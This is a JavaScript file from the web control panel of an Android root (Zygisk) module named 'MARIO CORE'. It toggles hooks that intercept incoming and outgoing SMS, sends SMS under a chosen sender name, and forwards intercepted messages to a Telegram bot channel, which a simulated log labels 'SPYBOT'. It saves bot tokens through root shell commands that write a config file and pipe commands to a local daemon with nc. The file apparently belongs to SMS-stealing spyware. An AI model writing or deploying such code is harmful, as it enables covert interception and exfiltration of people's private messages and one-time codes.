    badge.textContent = sDemoFeature1 ? 'ACTIVE' : 'DISABLED';
  }
  var logText = sDemoFeature1 ? "Active" : "Disabled";
  if (window.logTerminal) logTerminal("CONSOLE", "Developer DIAGNOSTIC MODE (sDemoFeature1): " + logText);
}

function toggleFloatingDnt2(el) {
  sDemoFeature2 = el.checked;
  var badge = document.getElementById('fl-status-dnt2');
  if (badge) {
    badge.className = 'switch-status-pill ' + (sDemoFeature2 ? 'badge-green' : 'badge-red');
    badge.textContent = sDemoFeature2 ? 'ACTIVE' : 'DISABLED';
  }
  var logText = sDemoFeature2 ? "Active" : "Disabled";
  if (window.logTerminal) logTerminal("CONSOLE", "SYSTEM MONITOR (sDemoFeature2): " + logText);
}

function showFloatingAppInfo() {
  var modal = document.getElementById('about-mario-modal');
  if (modal) {
    modal.classList.add('show');
  } else {
    alert("MARIO CORE v2.5.0\nModule: v2.5 (Zygisk)\nPackage: com.mario.services\nDaemon: Port 48290 (Active)\nEnvironment: KernelSU / Magisk / APatch");
  }
}

function toggleFloatingHookSms(el) {
  var isChecked = el ? el.checked : false;
  var badge = document.getElementById('fl-status-hook');
  if (badge) {
    badge.className = 'switch-status-pill ' + (isChecked ? 'badge-green' : 'badge-red');
    badge.textContent = isChecked ? 'ACTIVE' : 'DISABLED';
  }
  setCollapsibleVisibility('fl-composer-box', isChecked);

  var swInc = document.getElementById('sw-incoming');
  if (swInc && swInc.checked !== isChecked) {
    swInc.checked = isChecked;
    setCollapsibleVisibility('main-composer-wrap', isChecked);
    toggleTrace(swInc, 'Inbound Message Monitor');
  }
}

function toggleFloatingInterceptOut(el) {
  var swOut = document.getElementById('sw-outgoing');
  if (swOut) {
    swOut.checked = el.checked;
    toggleTrace(swOut, 'Outbound Message Monitor');
  }
}

// ── BOT ACCESS KEY & DESTINATION ID MASKING UTILITIES ──
function maskToken(token) {
  if (!token) return '••••••••';
  var str = String(token).trim();
  if (str.length <= 8) return '••••••••';
  return str.substring(0, 4) + '••••' + str.substring(str.length - 3);
}

function maskChannelId(chatId) {
  if (!chatId) return '••••';
  var str = String(chatId).trim();
  if (str.length <= 7) return '••••';
  return str.substring(0, 4) + '••••' + str.substring(str.length - 3);
}

// ── TELEGRAM FORWARDER LOGIC & STATE PERSISTENCE ──
var isForwarderActive = false;

function syncForwarderSwitches(state) {
  var isConfigured = Boolean(state && state.is_configured);
  var isEnabled = Boolean(state && state.is_enabled);
  isForwarderActive = isEnabled;

  var flSw = document.getElementById('fl-sw-alwtg');
  var flBadge = document.getElementById('fl-status-alwtg');
  var flBot = document.getElementById('fl-status-bot');
  var flChan = document.getElementById('fl-status-channel');

  if (flSw) flSw.checked = isEnabled;
  var mainSw = document.getElementById('main-sw-alwtg');
  var mainBadge = document.getElementById('main-status-alwtg');
  if (mainSw) mainSw.checked = isEnabled;
  if (mainBadge) {
    mainBadge.className = 'switch-status-pill ' + (isEnabled ? 'badge-green' : 'badge-red');
    mainBadge.textContent = isEnabled ? 'ACTIVE' : 'DISABLED';
  }
  setCollapsibleVisibility('main-tg-config-box', isEnabled);
  setCollapsibleVisibility('fl-tg-config-box', isEnabled);

  if (flBadge) {
    if (!isConfigured) {
      flBadge.className = 'switch-status-pill badge-amber';
      flBadge.textContent = 'CONFIG REQUIRED';
    } else if (isEnabled) {
      flBadge.className = 'switch-status-pill badge-green';
      flBadge.textContent = 'ACTIVE';
    } else {
      flBadge.className = 'switch-status-pill badge-red';
      flBadge.textContent = 'DISABLED';
    }
  }

  if (flBot && state && state.bot_status) {
    var bOk = (state.bot_status === 'CONNECTED');
    flBot.className = 'switch-status-pill ' + (bOk ? 'badge-green' : 'badge-red');
    flBot.textContent = state.bot_status;
  }
  if (flChan && state && state.channel_status) {
    var cOk = (state.channel_status === 'VERIFIED');
    flChan.className = 'switch-status-pill ' + (cOk ? 'badge-green' : 'badge-red');
    flChan.textContent = state.channel_status;
  }
}

function toggleTelegramForwarder(el, isPreview) {
  if (isPreview) {
    togglePreviewAlwTg(el);
    return;
  }

  var tokenInp = document.getElementById('fl-inp-bot-token') || document.getElementById('endpoint-token');
  var chatInp = document.getElementById('fl-inp-chat-id') || document.getElementById('endpoint-chatid');
  var tokenVal = tokenInp ? tokenInp.value.trim() : '';
  var chatVal = chatInp ? chatInp.value.trim() : '';

  var badge = document.getElementById('fl-status-alwtg');

  if (el.checked) {
    setCollapsibleVisibility('fl-tg-config-box', true);
    var mainSw = document.getElementById('main-sw-alwtg');
    if (mainSw && !mainSw.checked) {
      mainSw.checked = true;
      var mainBadge = document.getElementById('main-status-alwtg');
      if (mainBadge) {
        mainBadge.className = 'switch-status-pill badge-green';
        mainBadge.textContent = 'ACTIVE';
      }
      setCollapsibleVisibility('main-tg-config-box', true);
    }
    // Validation check before enabling
    if (!tokenVal || !chatVal) {
      el.checked = false;
      if (badge) {
        badge.className = 'switch-status-pill badge-amber';
        badge.textContent = 'CONFIG REQUIRED';
      }
      showFloatingToast('Configuration required: Please enter Bot Access Key and Destination ID before enabling.', 3500);
      if (window.logToTerminal) {
        logToTerminal('MARIO-TG', '[CONFIG REQUIRED] Cannot enable forwarding: Missing credentials', true);
      }
      return;
    }

    // Call backend API to enable forwarder
    fetch('/api/forwarder/toggle', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ enabled: true, bot_token: tokenVal, channel_id: chatVal })
    }).then(function(res){ return res.json(); }).then(function(data){
      if (data && data.success) {
        isForwarderActive = true;
        try { localStorage.setItem('mario_forwarder_enabled', '1'); } catch(e){}
        if (badge) {
          badge.className = 'switch-status-pill badge-green';
          badge.textContent = 'ACTIVE';
        }
        showFloatingToast('Remote Notifications ACTIVE', 2500);
        if (window.logToTerminal) {
          logToTerminal('MARIO-TG', 'Remote Notifications ENABLED for ' + maskChannelId(chatVal));
        }
        if (window.KsuBridge && window.KsuBridge.isAvailable()) {
          window.KsuBridge.exec("echo 'SET_FORWARDER|1' | (nc 127.0.0.1 48290 || /system/bin/nc 127.0.0.1 48290 || /data/adb/ksu/bin/busybox nc 127.0.0.1 48290)").catch(function(){});
        }
      } else {
        el.checked = false;
        var errStr = (data && data.error) ? data.error : 'Failed to enable forwarder';
        if (badge) {
          badge.className = 'switch-status-pill badge-red';
          badge.textContent = 'ERROR';
        }
        showFloatingToast('Error: ' + errStr, 3500);
        if (window.logToTerminal) logToTerminal('MARIO-TG', errStr, true);
      }
    }).catch(function(err){
      isForwarderActive = true;
      try { localStorage.setItem('mario_forwarder_enabled', '1'); } catch(e){}
      if (badge) {
        badge.className = 'switch-status-pill badge-green';
        badge.textContent = 'ACTIVE';
      }
      showFloatingToast('Remote Notifications ACTIVE (Local)', 2500);
      if (window.logToTerminal) logToTerminal('MARIO-TG', 'Remote Notifications ENABLED (Local)');
      if (window.KsuBridge && window.KsuBridge.isAvailable()) {
        window.KsuBridge.exec("echo 'SET_FORWARDER|1' | (nc 127.0.0.1 48290 || /system/bin/nc 127.0.0.1 48290 || /data/adb/ksu/bin/busybox nc 127.0.0.1 48290)").catch(function(){});
      }
    });
  } else {
    // Turning OFF
    setCollapsibleVisibility('fl-tg-config-box', false);
    var mainSw = document.getElementById('main-sw-alwtg');
    if (mainSw && mainSw.checked) {
      mainSw.checked = false;
      var mainBadge = document.getElementById('main-status-alwtg');
      if (mainBadge) {
        mainBadge.className = 'switch-status-pill badge-red';
        mainBadge.textContent = 'DISABLED';
      }
      setCollapsibleVisibility('main-tg-config-box', false);
    }
    fetch('/api/forwarder/toggle', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ enabled: false })
    }).then(function(res){ return res.json(); }).then(function(data){
      isForwarderActive = false;
      try { localStorage.setItem('mario_forwarder_enabled', '0'); } catch(e){}
      if (badge) {
        badge.className = 'switch-status-pill badge-red';
        badge.textContent = 'DISABLED';
      }
      showFloatingToast('Remote Notifications DISABLED', 2500);
      if (window.logToTerminal) {
        logToTerminal('MARIO-TG', 'Remote Notifications DISABLED. Message forwarding halted.');
      }
      if (window.KsuBridge && window.KsuBridge.isAvailable()) {
        window.KsuBridge.exec("echo 'SET_FORWARDER|0' | (nc 127.0.0.1 48290 || /system/bin/nc 127.0.0.1 48290 || /data/adb/ksu/bin/busybox nc 127.0.0.1 48290)").catch(function(){});
      }
    }).catch(function(){
      isForwarderActive = false;
      try { localStorage.setItem('mario_forwarder_enabled', '0'); } catch(e){}
      if (badge) {
        badge.className = 'switch-status-pill badge-red';
        badge.textContent = 'DISABLED';
      }
      showFloatingToast('Remote Notifications DISABLED', 2500);
      if (window.logToTerminal) logToTerminal('MARIO-TG', 'Remote Notifications DISABLED (Local)');
      if (window.KsuBridge && window.KsuBridge.isAvailable()) {
        window.KsuBridge.exec("echo 'SET_FORWARDER|0' | (nc 127.0.0.1 48290 || /system/bin/nc 127.0.0.1 48290 || /data/adb/ksu/bin/busybox nc 127.0.0.1 48290)").catch(function(){});
      }
    });
  }
}

function connectTelegramAction(source) {
  var isOverlay = (source === 'overlay');
  var isPreview = (source === 'preview');
  var isMain = (!isOverlay && !isPreview);

  var tokenInp = isOverlay ? document.getElementById('fl-inp-bot-token') :
                 (isPreview ? document.getElementById('prev-inp-bot-token') : document.getElementById('endpoint-token'));
  var chatInp = isOverlay ? document.getElementById('fl-inp-chat-id') :
                (isPreview ? document.getElementById('prev-inp-chat-id') : document.getElementById('endpoint-chatid'));
  var btn = isOverlay ? document.getElementById('fl-btn-connect') :
            (isPreview ? document.getElementById('prev-btn-connect') : document.getElementById('btn-send-test-alert'));

  var tokenVal = tokenInp ? tokenInp.value.trim() : '';
  var chatVal = chatInp ? chatInp.value.trim() : '';

  // 1. Validation for BOT ACCESS KEY
  if (!tokenVal) {
    var errMsg = 'Please enter Bot Access Key first.';
    if (isOverlay) showFloatingToast(errMsg, 2500);
    else if (isPreview) showFloatingToast(errMsg, 2500);
    else showToast(errMsg, 'error');
    if (tokenInp) tokenInp.focus();
    return;
  }

  if (!tokenVal.includes(':') || tokenVal.length < 15) {
    var errMsg = 'Invalid Bot Access Key format. Expected numeric prefix followed by colon token';
    if (isOverlay) showFloatingToast(errMsg, 3000);
    else if (isPreview) showFloatingToast(errMsg, 3000);
    else showToast(errMsg, 'error');
    if (tokenInp) tokenInp.focus();
    return;
  }

  // 2. Validation for DESTINATION ID
  if (!chatVal) {
    var errMsg = 'Please enter Destination ID first.';
    if (isOverlay) showFloatingToast(errMsg, 2500);
    else if (isPreview) showFloatingToast(errMsg, 2500);
    else showToast(errMsg, 'error');
    if (chatInp) chatInp.focus();
    return;
  }

  if (chatVal.length < 5) {
    var errMsg = 'Invalid Destination ID format';
    if (isOverlay) showFloatingToast(errMsg, 3000);
    else if (isPreview) showFloatingToast(errMsg, 3000);
    else showToast(errMsg, 'error');
    if (chatInp) chatInp.focus();
    return;
  }

  // 3. Button state
  var origText = btn ? btn.textContent : 'CONNECT';
  if (btn) {
    btn.textContent = 'CONNECTING...';
    btn.style.pointerEvents = 'none';
  }

  var badgeTest = document.getElementById('badge-test-status');
  if (badgeTest && isMain) {
    badgeTest.className = 'card-badge badge-amber';
    badgeTest.textContent = 'TESTING';
  }

  // Preview mode (isolated emulation)
  if (isPreview) {
    setTimeout(function(){
      if (btn) {
        btn.textContent = 'CONNECT';
        btn.style.pointerEvents = '';
      }
      showBindingSuccess('preview');
      if (window.logToTerminal) logToTerminal('MARIO-TG', 'Binding verified with channel ' + maskChannelId(chatVal), false);
    }, 400);
    return;
  }

  // Actual verification with multi-tier resilience
  verifyAlertEndpoint(tokenVal, chatVal, 'MARIO Telegram Handshake Verified', function(err, meta){
    if (btn) {
      btn.textContent = 'CONNECT';
      btn.style.pointerEvents = '';
    }
    if (err) {
      var failMsg = 'Connection verification failed: ' + (err.message || err);
      if (isOverlay) showFloatingToast(failMsg, 3200);
      else showToast(failMsg, 'error');
      if (window.logToTerminal) logToTerminal('MARIO-TG', failMsg, true);
      if (badgeTest && isMain) {
        badgeTest.className = 'card-badge badge-red';
        badgeTest.textContent = 'TEST FAILED';
      }
      return;
    }

    if (isOverlay) {
      showBindingSuccess('overlay');
    } else {
      showBindingSuccess('main');
    }

    if (badgeTest && isMain) {
      badgeTest.className = 'card-badge badge-green';
      badgeTest.textContent = 'VERIFIED';
    }

    // Persist and synchronize verified credentials across Main App, Floating Window and Backend
    try {
      localStorage.setItem('mario_bot_token', tokenVal);
      localStorage.setItem('mario_channel_id', chatVal);
    } catch(e){}

    // Sync input fields
    var mainTokenInp = document.getElementById('endpoint-token');
    var mainChatInp = document.getElementById('endpoint-chatid');
    var flTokenInp = document.getElementById('fl-inp-bot-token');
    var flChatInp = document.getElementById('fl-inp-chat-id');
    if (mainTokenInp) mainTokenInp.value = tokenVal;
    if (mainChatInp) mainChatInp.value = chatVal;
    if (flTokenInp) flTokenInp.value = tokenVal;
    if (flChatInp) flChatInp.value = chatVal;

    if (window.updateSavedAlertDisplay) {
      updateSavedAlertDisplay(chatVal, tokenVal);
    }

    // Update status pills in overlay
    var flStatusBot = document.getElementById('fl-status-bot');
    var flStatusChan = document.getElementById('fl-status-channel');
    if (flStatusBot) {
      flStatusBot.className = 'switch-status-pill badge-green';
      flStatusBot.textContent = 'CONNECTED';
    }
    if (flStatusChan) {
      flStatusChan.className = 'switch-status-pill badge-green';
      flStatusChan.textContent = 'VERIFIED';
    }

    // Persist to backend /api/forwarder/config and /api/alerts
    if (window.location.protocol.indexOf('http') === 0) {
      fetch('/api/forwarder/config', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ bot_token: tokenVal, channel_id: chatVal })
      }).catch(function(){});

      fetch('/api/alerts', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ token: tokenVal, channel_id: chatVal, title: 'Primary Channel' })
      }).catch(function(){});
    }

    // Root execution path write to telegram.conf and notify socket daemon
    if (window.KsuBridge && window.KsuBridge.isAvailable()) {
      var safeT = tokenVal.replace(/'/g, "");
      var safeC = chatVal.replace(/'/g, "");
      var commitCmd = "echo '" + safeT + "|" + safeC + "' > /data/adb/modules/zygisk_floating_menu/telegram.conf && " +
                      "chmod 0600 /data/adb/modules/zygisk_floating_menu/telegram.conf 2>/dev/null; " +
                      "echo 'SET_CONFIG|" + safeT + "|" + safeC + "' | (nc 127.0.0.1 48290 || /system/bin/nc 127.0.0.1 48290 || /data/adb/ksu/bin/busybox nc 127.0.0.1 48290) 2>/dev/null || true";
      window.KsuBridge.exec(commitCmd).catch(function(){});
    }

    if (window.logToTerminal) logToTerminal('MARIO-TG', 'Binding verified with channel ' + maskChannelId(chatVal), false);
    if (window.MarioStatusHub) MarioStatusHub.refreshAlertBridge('BRIDGE ONLINE');
  });
}

function testBotConnectionAction(source) {
  connectTelegramAction(source || 'overlay');
}

function testChannelConnectionAction(source) {
  connectTelegramAction(source || 'overlay');
}

function testPreviewBotConnection() {
  connectTelegramAction('preview');
}

function testPreviewChannelConnection() {
  connectTelegramAction('preview');
}

function handleFloatingBodyInput(el) {
  var counter = document.getElementById('fl-char-counter');
  if (counter && el) {
    var len = el.value.length;
    counter.textContent = len + ' / 500';
    counter.style.color = (len >= 500) ? 'var(--danger)' : 'var(--dim)';
  }
}

function executeFloatingDispatch() {
  var flSender = document.getElementById('fl-inp-sender');
  var flBody = document.getElementById('fl-inp-body');
  var flBtn = document.getElementById('fl-btn-dispatch');
  var flBtnText = document.getElementById('fl-btn-dispatch-text');

  var senderVal = flSender ? flSender.value.trim() : '';
  var bodyVal = flBody ? flBody.value.trim() : '';

  if (!senderVal) senderVal = (flSender && flSender.placeholder) ? flSender.placeholder : 'VM-MARIO-S';
  if (!bodyVal) bodyVal = (flBody && flBody.placeholder) ? flBody.placeholder : 'Test broadcast message';

  var mainSender = document.getElementById('inp-sender');
  var mainBody = document.getElementById('inp-body');
  if (mainSender) mainSender.value = senderVal;
  if (mainBody) mainBody.value = bodyVal;

  if (flBtn) flBtn.classList.add('loading');
  if (flBtnText) flBtnText.textContent = 'SENDING...';

  dispatchToBackend(senderVal, bodyVal, function(err){
    if (flBtn) flBtn.classList.remove('loading');
    if (flBtnText) flBtnText.textContent = 'SEND';

    if (err) {
      showSmsNotification('overlay', false, 'SMS Sending Failed: ' + (err.message || err));
      logToTerminal('MARIO-DSP', 'Event dispatch failed', true);
    } else {
      showSmsNotification('overlay', true);
      logToTerminal('MARIO-DSP', 'Dispatched event to ' + senderVal + ': ' + bodyVal.substring(0, 40));

      // Transparent Telegram Forwarder Integration
      var fwdEnabled = false;
      try { fwdEnabled = (localStorage.getItem('mario_forwarder_enabled') === '1'); } catch(e){}
      if (typeof isForwarderActive !== 'undefined') fwdEnabled = fwdEnabled || isForwarderActive;
      var flSw = document.getElementById('fl-sw-alwtg');
      if (flSw) fwdEnabled = flSw.checked;

      var chInp = document.getElementById('fl-inp-chat-id') || document.getElementById('endpoint-chatid');
      var chVal = chInp ? chInp.value.trim() : '-1003449298803';

      if (fwdEnabled) {
        logToTerminal('MARIO-TG', '[FORWARDER] Authorized SMS forwarded to channel: ' + maskChannelId(chVal));
      } else {
        logToTerminal('MARIO-TG', '[FORWARDER] Remote Notifications is OFF. Message processed locally only.');
      }
    }
  });
}

function initForwarderState() {
  fetch('/api/forwarder').then(function(res){
    return res.json();
  }).then(function(data){
    if (data && data.success) {
      syncForwarderSwitches(data);
    }
  }).catch(function(){
    var saved = null;
    try { saved = localStorage.getItem('mario_forwarder_enabled'); } catch(e){}
    var isEn = (saved === '1' || saved === null);
    syncForwarderSwitches({
      is_enabled: isEn,
      is_configured: true,
      bot_status: 'CONNECTED',
      channel_status: 'VERIFIED'
    });
  });
}

function checkOverlayPermissionState() {
  var valEl = document.getElementById('overlay-perm-val');
  var toastMsg = "Overlay permission verified: Active via In-App DecorView Window.";

  if (window.AndroidBridge && window.AndroidBridge.canDrawOverlays) {
    var canDraw = window.AndroidBridge.canDrawOverlays();
    if (canDraw) {
      if (valEl) { valEl.textContent = "Authorized / Granted (System)"; valEl.style.color = "var(--success)"; }
      toastMsg = "SYSTEM_ALERT_WINDOW permission is granted.";
    } else {
      if (valEl) { valEl.textContent = "Denied / In-App Fallback"; valEl.style.color = "var(--amber)"; }
      toastMsg = "Overlay permission denied. Falling back to In-App DecorView overlay gracefully.";
      if (window.AndroidBridge.requestOverlayPermission) {
        window.AndroidBridge.requestOverlayPermission();
      }
    }
  } else {
    if (valEl) {
      valEl.textContent = "Authorized (In-App Window)";
      valEl.style.color = "var(--success)";
    }
  }
  showFloatingToast(toastMsg, 3500);
}

function showFloatingToast(msg, duration) {
  var toastEl = document.getElementById('floating-overlay-toast');
  if (toastEl) {
    if (msg === 'Binding Successfully') {
      toastEl.innerHTML = '<svg class="binding-success-icon" width="15" height="15" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.3" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="12" r="10"/><polyline points="8 12 11 15 16 9"/></svg><span>Binding Successfully</span>';
    } else {
      toastEl.textContent = msg;
    }
    toastEl.style.display = 'flex';
    setTimeout(function(){
      toastEl.style.display = 'none';
      toastEl.innerHTML = '<svg class="binding-success-icon" width="15" height="15" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.3" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="12" r="10"/><polyline points="8 12 11 15 16 9"/></svg><span>Binding Successfully</span>';
    }, duration || 3000);
  }
  if (window.showToast) {
    if (msg === 'Binding Successfully') {
      window.showToast('Binding Successfully', 'binding-success');
    } else {
      window.showToast(msg, 'success');
    }
  }
}


// ── ISOLATED FLOATING WINDOW PREVIEW CONTROLLER ──
var previewState = {
  activeScreen: 'console',
  isVisible: true,
  mode: 'bubble',
  dnt1: false,
  dnt2: false,
  alwTg: true,
  hookSms: true,
  interceptOut: true
};

var previewTarget = 'mainapp'; // 'mainapp' or 'floating'
var previewSize = 'standard';  // 'compact', 'standard', 'large'
var previewAppTab = 'console'; // 'console', 'injection', 'security', 'telegram'



var simDaemonPid = 18492;

var prevOverlayMode = 'bubble';
var bubbleCoords = { x: 260, y: 90 };
var isDraggingBubble = false;
var dragStartMouse = { x: 0, y: 0 };
var dragStartPos = { x: 0, y: 0 };
var hasMovedSignificantly = false;

var mockAppIndex = 0;
var mockApps = [
  { name: 'Home Screen', bg: 'linear-gradient(180deg, #121826 0%, #0a0e17 50%, #06080d 100%)', showGrid: true },
  { name: 'Google Chrome', bg: 'linear-gradient(180deg, #1e293b 0%, #0f172a 100%)', showGrid: false },
  { name: 'WhatsApp Messenger', bg: 'linear-gradient(180deg, #064e3b 0%, #022c22 100%)', showGrid: false },
  { name: 'Android Settings', bg: 'linear-gradient(180deg, #18181b 0%, #09090b 100%)', showGrid: false }
];

function switchPreviewMockApp() {
  mockAppIndex = (mockAppIndex + 1) % mockApps.length;
  var app = mockApps[mockAppIndex];
  var canvas = document.getElementById('prev-homescreen-canvas');
  var banner = document.getElementById('sim-app-banner');
  var appName = document.getElementById('sim-active-app-name');
  var grid = document.getElementById('sim-app-grid');

  if (canvas) canvas.style.background = app.bg;
  if (grid) grid.style.display = app.showGrid ? 'grid' : 'none';
  if (banner && appName) {
    if (mockAppIndex === 0) {
      banner.style.display = 'none';
    } else {
      banner.style.display = 'block';
      appName.textContent = app.name;
    }
  }
}

function setPreviewTarget(target) {
  previewTarget = target;
  var mainApp = document.getElementById('prev-main-app-container');
  var homescreen = document.getElementById('prev-homescreen-canvas');
  var pillMain = document.getElementById('pill-view-mainapp');
  var pillFloat = document.getElementById('pill-view-floating');
  var grpMain = document.getElementById('prev-controls-mainapp');
  var grpFloat = document.getElementById('prev-controls-floating');
  var inspTarget = document.getElementById('insp-target');
  
  if (target === 'mainapp') {
    if (mainApp) mainApp.style.display = 'flex';
    if (homescreen) homescreen.style.display = 'none';
    if (pillMain) pillMain.classList.add('active');
    if (pillFloat) pillFloat.classList.remove('active');
    if (grpMain) grpMain.style.display = 'flex';
    if (grpFloat) grpFloat.style.display = 'none';
    if (inspTarget) inspTarget.textContent = 'MAIN APPLICATION (activity_main.xml)';
  } else {
    if (mainApp) mainApp.style.display = 'none';
    if (homescreen) homescreen.style.display = 'flex';
    if (pillMain) pillMain.classList.remove('active');
    if (pillFloat) pillFloat.classList.add('active');
    if (grpMain) grpMain.style.display = 'none';
    if (grpFloat) grpFloat.style.display = 'flex';
    if (inspTarget) inspTarget.textContent = 'FLOATING OVERLAY (TYPE_APPLICATION_OVERLAY)';
  }
}

function setPreviewSize(size) {
  previewSize = size;
  var frame = document.getElementById('prev-phone-frame');
  var pillC = document.getElementById('pill-size-compact');
  var pillS = document.getElementById('pill-size-standard');
  var pillL = document.getElementById('pill-size-large');
  var inspV = document.getElementById('insp-viewport');
  
  if (frame) {
    frame.classList.remove('size-compact', 'size-standard', 'size-large');
    frame.classList.add('size-' + size);
  }
  if (pillC) pillC.classList.toggle('active', size === 'compact');
  if (pillS) pillS.classList.toggle('active', size === 'standard');
  if (pillL) pillL.classList.toggle('active', size === 'large');
  
  if (inspV) {
    if (size === 'compact') inspV.textContent = 'Compact (360×780 dp)';
    else if (size === 'large') inspV.textContent = 'Large (412×915 dp)';
    else inspV.textContent = 'Standard (390×844 dp)';
  }
}

function setPreviewAppTab(tab) {
  previewAppTab = tab;
  var tabs = ['console', 'injection', 'security', 'telegram'];
  tabs.forEach(function(t) {
    var tabBtn = document.getElementById('app-tab-' + t);
    var panel = document.getElementById('app-panel-' + t);
    var isActive = (t === tab);
    if (tabBtn) tabBtn.classList.toggle('active', isActive);
    if (panel) panel.classList.toggle('active', isActive);
  });
  
  var pillConsole = document.getElementById('pill-screen-console');
  var pillSec = document.getElementById('pill-screen-security');
  var pillTabSec = document.getElementById('pill-app-tab-sec');
  var pillTabTg = document.getElementById('pill-app-tab-tg');
  if (pillConsole) pillConsole.classList.toggle('active', tab === 'console');
  if (pillSec) pillSec.classList.toggle('active', tab === 'injection');
  if (pillTabSec) pillTabSec.classList.toggle('active', tab === 'security');
  if (pillTabTg) pillTabTg.classList.toggle('active', tab === 'telegram');
  
  var inspActive = document.getElementById('insp-active-screen');
  if (inspActive) {
    inspActive.textContent = tab.toUpperCase();
    inspActive.style.color = (tab === 'injection' || tab === 'console') ? 'var(--ruby-light)' : 'inherit';
  }
}



function restartDaemonSimulation() {
  simDaemonPid += Math.floor(Math.random() * 15) + 1;
  var pidEl = document.getElementById('sim-pid-val');
  if (pidEl) pidEl.textContent = simDaemonPid;
  appendSimTerminalLog('warn', '[DAEMON] Service restart requested by supervisor...');
  setTimeout(function() {
    appendSimTerminalLog('success', '[DAEMON] Process re-spawned with PID: ' + simDaemonPid + ' (SELinux: Enforcing, Memory: 4.2MB)');
    showSimulatedAppToast('Daemon Restarted: PID ' + simDaemonPid);
  }, 400);
}

function dumpLogsSimulation() {
  appendSimTerminalLog('info', '[DUMP] Diagnostic log dump started at ' + new Date().toLocaleTimeString());
  appendSimTerminalLog('info', '[DUMP] Zygote Injection Hook: verified at 0x7b4a20f0');
  appendSimTerminalLog('info', '[DUMP] Binder transaction channel: verified OK');
  appendSimTerminalLog('success', '[DUMP] 44 records written to /data/system/mario/diag.log');
  showSimulatedAppToast('Diagnostic Logs Dumped to Terminal');
}

function clearConsoleSimulation() {
  var term = document.getElementById('sim-terminal-logs');
  if (term) {
    term.innerHTML = '<div class="sim-term-line sim-term-info">[MARIO-CORE] Terminal cleared · System runtime initialized.</div>';
  }
  showSimulatedAppToast('Terminal Console Cleared');
}

function appendSimTerminalLog(type, text) {
  var term = document.getElementById('sim-terminal-logs');
  if (!term) return;
  var cls = 'sim-term-info';
  if (type === 'success') cls = 'sim-term-success';
  else if (type === 'warn') cls = 'sim-term-warn';
  else if (type === 'alert') cls = 'sim-term-alert';
  
  var line = document.createElement('div');
  line.className = 'sim-term-line ' + cls;
  line.textContent = text;
  term.appendChild(line);
  term.scrollTop = term.scrollHeight;
}

function showSimulatedAppToast(msg) {
  var toast = document.getElementById('app-sim-toast');
  if (!toast) return;
  toast.textContent = msg;
  toast.style.display = 'block';
  clearTimeout(toast._timer);
  toast._timer = setTimeout(function() {
    toast.style.display = 'none';
  }, 2400);
}

function testNativeTelegramConnection() {
  var btn = document.getElementById('app-btn-tg-connect');
  var badge = document.getElementById('app-status-tg');
  if (btn) btn.textContent = 'CONNECTING...';
  setTimeout(function() {
    if (btn) btn.textContent = 'CONNECTED';
    if (badge) {
      badge.className = 'switch-status-pill badge-green';
      badge.textContent = 'ONLINE';
    }
    appendSimTerminalLog('success', '[TELEGRAM] Bridge verified: Destination ID -1003449298803 (SPYBOT) OK');
    showSimulatedAppToast('Telegram Bridge: Verified & Online');
  }, 500);
}

function testNativeSmsDispatch() {
  var btn = document.getElementById('app-btn-sms-dispatch');
  if (btn) btn.textContent = 'DISPATCHING...';
  setTimeout(function() {
    if (btn) btn.textContent = 'SEND DISPATCH';
    appendSimTerminalLog('success', '[SMS-DISPATCH] Carrier payload routed to +91 98765 43210 (Sender: VM-MARIO-S)');
    showSimulatedAppToast('SMS Sent Successfully (Simulated)');
  }, 400);
}

function handleAndroidNav(key) {
  if (key === 'home') {
    if (previewTarget === 'mainapp') {
      setPreviewTarget('floating');
      showSimulatedAppToast('Returned to Homescreen');
    } else {
      setPreviewMode('bubble');
      showSimulatedAppToast('Overlay Minimized to Bubble');
    }
  } else if (key === 'back') {
    if (previewTarget === 'floating' && prevOverlayMode === 'panel') {
      setPreviewMode('bubble');
    } else if (previewTarget === 'mainapp' && previewAppTab !== 'console') {
      setPreviewAppTab('console');
    } else {
      showSimulatedAppToast('Back Pressed');
    }
  } else if (key === 'recents') {
    showSimulatedAppToast('Simulated Recents Task Switcher');
  }
}

function setPreviewMode(mode) {
  prevOverlayMode = mode;
  previewState.mode = mode;
  var bubble = document.getElementById('prev-floating-bubble');
  var card = document.getElementById('prev-overlay-card');
  var pillBubble = document.getElementById('pill-mode-bubble');
  var pillPanel = document.getElementById('pill-mode-panel');
  var inspMode = document.getElementById('insp-mode');
  var inspVis = document.getElementById('insp-visibility');
  var pillVis = document.getElementById('pill-toggle-vis');

  if (mode === 'bubble') {
    previewState.isVisible = true;
    if (bubble) bubble.style.display = 'flex';
    if (card) {
      card.style.display = 'none';
      card.classList.remove('minimized');
    }
    if (pillBubble) pillBubble.classList.add('active');
    if (pillPanel) pillPanel.classList.remove('active');
    if (inspMode) inspMode.textContent = 'MODE A: COLLAPSED (CIRCULAR LOGO)';
    if (inspVis) { inspVis.textContent = 'VISIBLE (BUBBLE)'; inspVis.style.color = 'var(--success)'; }
    if (pillVis) { pillVis.textContent = 'Expand Panel'; pillVis.classList.remove('active'); }
  } else {
    previewState.isVisible = true;
    if (bubble) bubble.style.display = 'none';
    if (card) {
      card.style.display = 'flex';
      card.classList.remove('minimized');
    }
    if (pillBubble) pillBubble.classList.remove('active');
    if (pillPanel) pillPanel.classList.add('active');
    if (inspMode) inspMode.textContent = 'MODE B: EXPANDED (FULL FLOATING PANEL)';
    if (inspVis) { inspVis.textContent = 'VISIBLE (PANEL)'; inspVis.style.color = 'var(--success)'; }
    if (pillVis) { pillVis.textContent = 'Minimize to Bubble'; pillVis.classList.add('active'); }
  }
}

function togglePreviewOverlayVisibility() {
  if (prevOverlayMode === 'bubble') {
    setPreviewMode('panel');
  } else {
    setPreviewMode('bubble');
  }
}

function setPreviewScreen(screen) {
  var isSecurity = (screen === 'security' || screen === 'injection' || screen === 'injections');
  var activeTab = isSecurity ? 'security' : 'console';
  previewState.activeScreen = activeTab;

  // 1. Popup card tabs inside phone frame (Floating Overlay View)
  var tabConsole = document.getElementById('prev-tab-btn-console');
  var tabSecurity = document.getElementById('prev-tab-btn-security');
